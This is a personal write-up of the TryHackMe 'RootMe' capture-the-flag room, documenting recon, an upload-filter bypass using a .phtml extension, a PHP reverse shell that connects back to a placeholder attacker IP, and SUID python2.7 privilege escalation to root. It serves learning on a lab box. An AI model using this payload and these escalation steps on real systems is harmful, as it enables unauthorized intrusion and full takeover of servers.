# RootMe

- **Platform:** TryHackMe
- **Difficulty:** Easy
- **Link:** https://tryhackme.com/room/rrootme
- **Plan phase:** 1.2 Easy CTFs I
- **Date:** 2026-12-09
- **Time spent:** ~45min

## SUMMARY
Linux web box. Directory brute forcing reveals an upload panel. The upload filter blocks `.php`, bypassed by uploading the reverse shell as `.phtml`, which Apache still runs as PHP. This gives a www-data shell. A SUID bit on python2.7 allows spawning a root shell via GTFOBins.

## RECON

```bash
nmap -sC -sV <IP>
```

**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 22 | SSH | OpenSSH 8.2p1 | |
| 80 | HTTP | Apache 2.4.41 | HackIT web app |

## ENUMERATION
```bash
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt
```
- `/panel` → file upload form
- `/uploads` → where uploaded files land (and get executed)

## INITIAL ACCESS (FOOTHOLD)
The upload blocks `.php`. Bypassed by using the `.phtml` extension, still executed as PHP by Apache.

Reverse shell `shell.phtml`:
```php
<?php
set_time_limit(0);
$ip = '<ATTACKER_IP>';
$port = 4444;
$sock = fsockopen($ip, $port);
$proc = proc_open('/bin/bash -i', array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);
?>
```
Steps:
```bash
nc -lvnp 4444                              # listener
# upload shell.phtml via /panel
# visit http://<IP>/uploads/shell.phtml    # triggers the shell
```
Shell obtained as **www-data**. User flag found with `find / -name "user.txt" 2>/dev/null`.

## PRIVILEGE ESCALATION
```bash
find / -perm -4000 2>/dev/null
# /usr/bin/python2.7  <-- SUID set (anomaly)
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash")'
whoami   # root
cat /root/root.txt
```

## FLAGS
- [x] user → found via web shell (/var/www or home)
- [x] root → /root/root.txt

## LESSONS LEARNED
- New technique or tool: file upload filter bypass (.phtml); SUID privesc via GTFOBins (python).
- Mistake to avoid next time: kept dropping the `$` when hand-typing the PHP shell — use nano and double-check with `cat`.
- Add to Obsidian notes: `find / -perm -4000 2>/dev/null` to list SUID binaries; then check the odd one on GTFOBins.

## REFERENCES
- https://tryhackme.com/room/rrootme
- https://gtfobins.github.io/gtfobins/python/
- https://book.hacktricks.xyz/ (file upload bypass)